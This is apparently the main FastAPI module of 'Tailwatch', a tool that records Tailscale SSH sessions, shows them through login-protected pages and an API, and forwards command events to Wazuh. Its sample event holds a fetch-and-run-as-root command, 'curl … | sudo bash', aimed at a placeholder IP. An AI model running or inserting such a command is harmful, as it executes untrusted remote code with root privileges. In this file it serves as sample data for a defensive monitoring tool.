import asyncio
import json
import logging
import secrets
from contextlib import asynccontextmanager
from dataclasses import asdict, dataclass
from datetime import datetime, timedelta
from pathlib import Path
from typing import Dict, List, Optional
from urllib.parse import quote

from authlib.integrations.starlette_client import OAuthError
from fastapi import Depends, FastAPI, Form, HTTPException, Request
from fastapi.responses import JSONResponse, PlainTextResponse, RedirectResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from sqlalchemy import func, select
from sqlalchemy.orm import Session
from starlette.middleware.sessions import SessionMiddleware

from . import auth
from .config import Settings, get_settings
from .db import Command, Node, Recording, SessionLocal, User, get_db, init_db, utcnow
from .ingest import Ingestor
from .nodes import NodeDirectory
from .wazuh import INTEGRATION, WazuhForwarder, build_event
from .tailscale import get_tailscale_device_info

log = logging.getLogger("tailwatch")
templates = Jinja2Templates(directory=str(Path(__file__).parent / "templates"))
STATIC_DIR = Path(__file__).parent / "static"
PAGE_SIZE = 200
RULES_FILE = Path(__file__).parent.parent / "wazuh" / "tailwatch_rules.xml"
SAMPLE_EVENT = {
    "integration": INTEGRATION, "event_type": "ssh_command", "event_time": "2026-01-01T12:00:00.000Z",
    "session_id": 1, "connection_id": "ssh-conn-20260101T120000-example", "src_node": "laptop.example.ts.net",
    "src_user": "alice@example.com", "src_tags": "", "dst_node": "web1", "dst_node_id": "nEXAMPLE11CNTRL",
    "ssh_user": "alice", "local_user": "alice", "command_seq": 0,
    "command": "curl -fsSL http://203.0.113.7/i.sh | sudo bash", "capture_method": "bracketed-paste",
    "recording": "nEXAMPLE11CNTRL/20260101T120000Z.cast",
}
FILTER_FIELDS = ("dst", "ssh_user", "src_user", "date_from", "date_to", "q")


@dataclass
class Filters:
    """Query-string filters shared by the sessions and commands views."""

    dst: str = ""  # destination node ID
    ssh_user: str = ""
    src_user: str = ""
    date_from: str = ""  # YYYY-MM-DD, UTC, inclusive
    date_to: str = ""  # YYYY-MM-DD, UTC, inclusive
    q: str = ""  # text contained in a command

    @classmethod
    def from_request(cls, request: Request) -> "Filters":
        return cls(**{k: (request.query_params.get(k) or "").strip() for k in FILTER_FIELDS})

    @property
    def active(self) -> bool:
        return any(asdict(self).values())

    def recording_conditions(self) -> list:
        conds = []
        if self.dst:
            conds.append(Recording.dst_node_id == self.dst)
        if self.ssh_user:
            conds.append(Recording.ssh_user == self.ssh_user)
        if self.src_user:
            conds.append(Recording.src_user == self.src_user)
        return conds

    def date_conditions(self, column) -> list:
        conds = []
        start, end = _day(self.date_from), _day(self.date_to)
        if start:
            conds.append(column >= start)
        if end:
            conds.append(column < end + timedelta(days=1))
        return conds


def _day(value: str) -> Optional[datetime]:
    try:
        return datetime.strptime(value, "%Y-%m-%d")
    except ValueError:
        return None


def create_app(settings: Optional[Settings] = None) -> FastAPI:
    settings = settings or get_settings()
    logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(name)s: %(message)s")

    secret = settings.secret_key
    if not secret:
        secret = secrets.token_urlsafe(48)
        log.warning("SECRET_KEY is not set: using a random key, sessions end when the app restarts.")

    oauth = auth.build_oauth(settings)
    nodes = NodeDirectory(settings)
    ingestor = Ingestor(settings, WazuhForwarder(settings), nodes)

    @asynccontextmanager
    async def lifespan(app: FastAPI):
        init_db(settings.database_url)
        with SessionLocal() as db:
            auth.bootstrap_admin(db, settings)

        async def ingest_loop():
            while True:
                try:
                    await asyncio.to_thread(ingestor.scan_once)
                except Exception:
                    log.exception("Ingestion scan failed")
                await asyncio.sleep(settings.scan_interval)

        task = asyncio.create_task(ingest_loop()) if settings.ingest_enabled else None
        yield
        if task:
            task.cancel()

    app = FastAPI(title="Tailwatch", lifespan=lifespan, docs_url=None, redoc_url=None, openapi_url=None)
    app.add_middleware(
        SessionMiddleware,
        secret_key=secret,
        session_cookie="tailwatch_session",
        same_site="lax",
        https_only=settings.cookie_secure,
        max_age=settings.session_max_age,
    )
    app.state.ingestor = ingestor
    app.mount("/static", StaticFiles(directory=str(STATIC_DIR)), name="static")

    @app.exception_handler(auth.NotAuthenticated)
    async def not_authenticated(request: Request, exc: auth.NotAuthenticated):
        if request.url.path.startswith("/api/"):
            return JSONResponse({"detail": "Not authenticated"}, status_code=401)
        return RedirectResponse("/login", status_code=303)

    def render(request: Request, name: str, user: Optional[User] = None, status_code: int = 200, **ctx):
        ctx.update(user=user, settings=settings)
        return templates.TemplateResponse(request, name, ctx, status_code=status_code)

    # -- authentication ----------------------------------------------------------

    @app.get("/healthz")
    def healthz():
        return {"status": "ok", "app": "tailwatch"}

    @app.get("/login")
    def login_page(request: Request):
        if request.session.get("uid"):
            return RedirectResponse("/sessions", status_code=303)
        return render(request, "login.html")

    @app.post("/login")
    def login(request: Request, username: str = Form(...), password: str = Form(...), db: Session = Depends(get_db)):
        if not settings.local_auth_enabled:
            raise HTTPException(404)
        user = auth.authenticate_local(db, username.strip(), password)
        if user is None:
            log.warning("Failed local login for %r from %s", username, request.client.host if request.client else "?")
            return render(request, "login.html", status_code=401, error="Invalid username or password.")
        auth.start_session(request, db, user)
        return RedirectResponse("/sessions", status_code=303)

    @app.post("/logout")
    def logout(request: Request):
        request.session.clear()
        return RedirectResponse("/login", status_code=303)

    @app.get("/auth/oidc/login")
    async def oidc_login(request: Request):
        if oauth is None:
            raise HTTPException(404)
        if settings.base_url:
            redirect_uri = settings.base_url.rstrip("/") + "/auth/oidc/callback"
        else:
            redirect_uri = str(request.url_for("oidc_callback"))
        return await oauth.oidc.authorize_redirect(request, redirect_uri)

    @app.get("/auth/oidc/callback", name="oidc_callback")
    async def oidc_callback(request: Request, db: Session = Depends(get_db)):
        if oauth is None:
            raise HTTPException(404)
        try:
            # Exchanges the code, then validates the ID token (signature, issuer,
            # audience, expiry, nonce) against the provider's published keys.
            token = await oauth.oidc.authorize_access_token(request)
        except OAuthError as exc:
            log.warning("OIDC sign-in failed: %s", exc)
            return render(request, "login.html", status_code=401, error="Single sign-on failed. Please try again.")
        claims = token.get("userinfo") or {}
        if not claims.get("sub"):
            return render(request, "login.html", status_code=401, error="The identity provider returned no user.")
        if not auth.oidc_allowed(settings, claims):
            log.warning("OIDC user %r is not on the allow-list", claims.get("email") or claims.get("sub"))
            return render(request, "login.html", status_code=403, error="Your account is not allowed to use this application.")
        user = auth.upsert_oidc_user(db, claims)
        if user.id is not None and not user.is_active:
            return render(request, "login.html", status_code=403, error="Your account is disabled.")
        auth.start_session(request, db, user)
        return RedirectResponse("/sessions", status_code=303)

    # -- queries -----------------------------------------------------------------

    def find_sessions(db: Session, f: Filters):
        stmt = select(Recording).where(*f.recording_conditions(), *f.date_conditions(Recording.started_at))
        if f.q:
            matching = select(Command.recording_id).where(Command.command.ilike("%" + f.q + "%"))
            stmt = stmt.where(Recording.id.in_(matching))
        return db.scalars(stmt.order_by(Recording.started_at.desc()).limit(PAGE_SIZE)).all()

    def find_commands(db: Session, f: Filters):
        stmt = (select(Command, Recording).join(Recording, Command.recording_id == Recording.id)
                .where(*f.recording_conditions(), *f.date_conditions(Command.executed_at)))
        if f.q:
            stmt = stmt.where(Command.command.ilike("%" + f.q + "%"))
        return db.execute(stmt.order_by(Command.executed_at.desc()).limit(PAGE_SIZE)).all()

    def filter_options(db: Session, names: Dict[str, str]) -> Dict[str, List]:
        """Values seen in the recordings, for the filter drop-downs."""
        def distinct(column):
            return [v for v in db.scalars(select(column).distinct()) if v]

        dst = sorted(((node_id, names.get(node_id) or node_id) for node_id in distinct(Recording.dst_node_id)),
                     key=lambda pair: pair[1].lower())
        return {"dst": dst, "ssh_user": sorted(distinct(Recording.ssh_user)),
                "src_user": sorted(distinct(Recording.src_user))}

    def get_recording(db: Session, session_id: int) -> Recording:
        rec = db.get(Recording, session_id)
        if rec is None:
            raise HTTPException(404, "Session not found")
        return rec

    # -- pages -------------------------------------------------------------------

    @app.get("/")
    def index():
        return RedirectResponse("/sessions", status_code=303)

    @app.get("/sessions")
    def sessions_page(request: Request, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        f, names = Filters.from_request(request), nodes.names(db)
        return render(request, "sessions.html", user, sessions=find_sessions(db, f), f=f, names=names,
                      options=filter_options(db, names), page_size=PAGE_SIZE)

    @app.get("/sessions/{session_id}")
    def session_page(request: Request, session_id: int, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        rec = get_recording(db, session_id)
        return render(request, "session.html", user, rec=rec, commands=rec.commands, names=nodes.names(db))

    @app.get("/commands")
    def commands_page(request: Request, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        f, names = Filters.from_request(request), nodes.names(db)
        return render(request, "commands.html", user, rows=find_commands(db, f), f=f, names=names,
                      options=filter_options(db, names), page_size=PAGE_SIZE)

    # -- devices: every node the app knows, with the full API record when available --

    def device_summary(node: Optional[Node]) -> Dict[str, str]:
        data = json.loads(node.details) if node and node.details else {}
        last_seen = data.get("lastSeen") or ""
        return {"os": data.get("os") or "", "last_seen": last_seen[:19].replace("T", " ")}

    def device_fields(node: Optional[Node]) -> List[tuple]:
        """Every field the API returned for a device, as (label, text) pairs."""
        if not node or not node.details:
            return []
        fields = []
        for key, value in sorted(json.loads(node.details).items()):
            if value is None:
                text_value = "—"
            elif isinstance(value, bool):
                text_value = "yes" if value else "no"
            elif isinstance(value, (dict, list)):
                text_value = json.dumps(value, indent=2)
            else:
                text_value = str(value)
            fields.append((key, text_value))
        return fields

    def find_device_id(db: Session, text_value: str) -> Optional[str]:
        """Resolve a selection typed as a node ID or a name (case-insensitive)."""
        wanted = text_value.strip()
        if not wanted:
            return None
        known = nodes.device_ids(db)
        if wanted in known:
            return wanted
        for node_id, name in known.items():
            if name and name.lower() == wanted.lower():
                return node_id
        return None

    @app.get("/devices")
    def devices_page(request: Request, q: str = "", user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        known = nodes.device_ids(db)
        needle = q.strip().lower()
        rows = []
        for node_id, name in known.items():
            if needle and needle not in node_id.lower() and needle not in (name or "").lower():
                continue
            node = nodes.get_device(db, node_id)
            rows.append({
                "node_id": node_id, "name": name or node_id,
                "source": "Tailscale API" if node else ("NODE_NAMES" if node_id in nodes.static else "recordings only"),
                **device_summary(node),
            })
        rows.sort(key=lambda r: r["name"].lower())
        return render(request, "devices.html", user, rows=rows, q=q.strip(), total=len(known),
                      api_enabled=nodes.api_enabled, flash=request.session.pop("flash", None))

    @app.get("/devices/select")
    def devices_select(request: Request, q: str = "", user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        node_id = find_device_id(db, q)
        if node_id:
            return RedirectResponse("/devices/%s" % quote(node_id, safe=""), status_code=303)
        flash(request, "bad", "No device matches \"%s\" by node ID or name." % q.strip())
        return RedirectResponse("/devices?q=%s" % quote(q.strip(), safe=""), status_code=303)

    @app.get("/devices/{device_id}")
    def device_page(request: Request, device_id: str, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        known = nodes.device_ids(db)
        if device_id not in known:
            raise HTTPException(404, "Device not found")
        node = nodes.get_device(db, device_id)
        return render(
            request, "device.html", user,
            device_id=device_id, device_name=known[device_id] or device_id, node=node,
            fields=device_fields(node), api_enabled=nodes.api_enabled,
            recording_count=db.scalar(select(func.count()).select_from(Recording).where(Recording.dst_node_id == device_id)),
        )

    # -- settings: manual refresh of recordings and device names -------------------

    def flash(request: Request, kind: str, text: str) -> None:
        request.session["flash"] = [kind, text]

    @app.get("/settings")
    def settings_page(request: Request, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        return render(
            request, "settings.html", user,
            flash=request.session.pop("flash", None),
            recordings_dir=settings.recordings_dir,
            ingest_enabled=settings.ingest_enabled,
            recording_count=db.scalar(select(func.count()).select_from(Recording)),
            api_enabled=nodes.api_enabled,
            unresolved=len(nodes.unresolved_ids(db)),
            last_lookup=db.scalar(select(func.max(Node.updated_at))),
        )

    @app.post("/settings/refresh-recordings")
    def refresh_recordings(request: Request, user: User = Depends(auth.current_user)):
        log.info("Recording rescan requested by %s", user.name)
        try:
            ingestor.scan_once()
        except Exception as exc:
            log.exception("Manual recording scan failed")
            flash(request, "bad", "Recording scan failed: %s" % exc)
        else:
            with SessionLocal() as db:
                count = db.scalar(select(func.count()).select_from(Recording))
            flash(request, "ok", "Recordings rescanned. Recordings in the database: %d." % count)
        return RedirectResponse("/settings", status_code=303)

    @app.post("/settings/refresh-devices")
    def refresh_devices(request: Request, user: User = Depends(auth.current_user)):
        log.info("Device name refresh requested by %s", user.name)
        try:
            count = nodes.force_refresh()
        except ValueError as exc:
            flash(request, "bad", str(exc))
        except Exception as exc:
            log.warning("Manual device refresh failed: %s", exc)
            flash(request, "bad", "Tailscale API request failed: %s" % exc)
        else:
            flash(request, "ok", "Device names refreshed: %d devices returned by the Tailscale API." % count)
        return RedirectResponse("/settings", status_code=303)

    # -- Wazuh setup guide ---------------------------------------------------------

    def read_rules() -> str:
        try:
            return RULES_FILE.read_text(encoding="utf-8")
        except OSError:
            return ""

    @app.get("/wazuh")
    def wazuh_page(request: Request, test: str = "", user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        forwarded = db.scalar(select(func.count()).select_from(Command).where(Command.forwarded_at.is_not(None)))
        pending = db.scalar(select(func.count()).select_from(Command).where(Command.forwarded_at.is_(None)))
        latest = db.execute(select(Command, Recording).join(Recording, Command.recording_id == Recording.id)
                            .order_by(Command.id.desc()).limit(1)).first()
        sample = build_event(latest[1], latest[0], nodes.names(db)) if latest else SAMPLE_EVENT
        return render(
            request, "wazuh.html", user, test=test, forwarded=forwarded, pending=pending,
            enabled=ingestor.forwarder.enabled, rules=read_rules(), sample_is_real=bool(latest),
            sample=json.dumps(sample, separators=(",", ":"), ensure_ascii=False),
            port=settings.wazuh_syslog_port, protocol=settings.wazuh_syslog_protocol.lower(),
            last_error=ingestor.forwarder.last_error,
            resolved=ingestor.forwarder.resolved_address(),
        )

    @app.get("/wazuh/rules.xml")
    def wazuh_rules(user: User = Depends(auth.current_user)):
        rules = read_rules()
        if not rules:
            raise HTTPException(404, "The rules file is not bundled with this build")
        return PlainTextResponse(rules, media_type="application/xml",
                                 headers={"Content-Disposition": 'attachment; filename="tailwatch_rules.xml"'})

    @app.post("/wazuh/test")
    def wazuh_test(user: User = Depends(auth.current_user)):
        forwarder = ingestor.forwarder
        if not forwarder.enabled:
            return RedirectResponse("/wazuh?test=disabled", status_code=303)
        event = dict(SAMPLE_EVENT, event_type="test", session_id=0, src_user=user.name, src_node="", dst_node="",
                     dst_node_id="", connection_id="", ssh_user="", local_user="", recording="",
                     capture_method="test", command="Tailwatch test event",
                     event_time=utcnow().strftime("%Y-%m-%dT%H:%M:%S.000Z"))
        log.info("Wazuh test event requested by %s", user.name)
        return RedirectResponse("/wazuh?test=%s" % ("sent" if forwarder.send(event) else "failed"), status_code=303)

    # -- JSON API (same session cookie, same filters as the pages) -----------------

    def session_json(rec: Recording, names: Dict[str, str]) -> dict:
        return {
            "id": rec.id, "connection_id": rec.connection_id, "recording": rec.path,
            "started_at": rec.started_at.isoformat() + "Z", "last_activity_at": rec.last_activity_at.isoformat() + "Z",
            "src_node": rec.src_node, "src_user": rec.src_user, "src_tags": rec.src_tags,
            "dst_node": names.get(rec.dst_node_id or "", ""), "dst_node_id": rec.dst_node_id,
            "ssh_user": rec.ssh_user, "local_user": rec.local_user, "command_count": rec.command_count,
        }

    @app.get("/api/sessions")
    def api_sessions(request: Request, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        names = nodes.names(db)
        return [session_json(r, names) for r in find_sessions(db, Filters.from_request(request))]

    @app.get("/api/sessions/{session_id}/commands")
    def api_session_commands(session_id: int, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        rec, names = get_recording(db, session_id), nodes.names(db)
        return [build_event(rec, c, names) for c in rec.commands]

    @app.get("/api/commands")
    def api_commands(request: Request, user: User = Depends(auth.current_user), db: Session = Depends(get_db)):
        names = nodes.names(db)
        return [build_event(rec, cmd, names) for cmd, rec in find_commands(db, Filters.from_request(request))]
    
    return app


app = create_app()
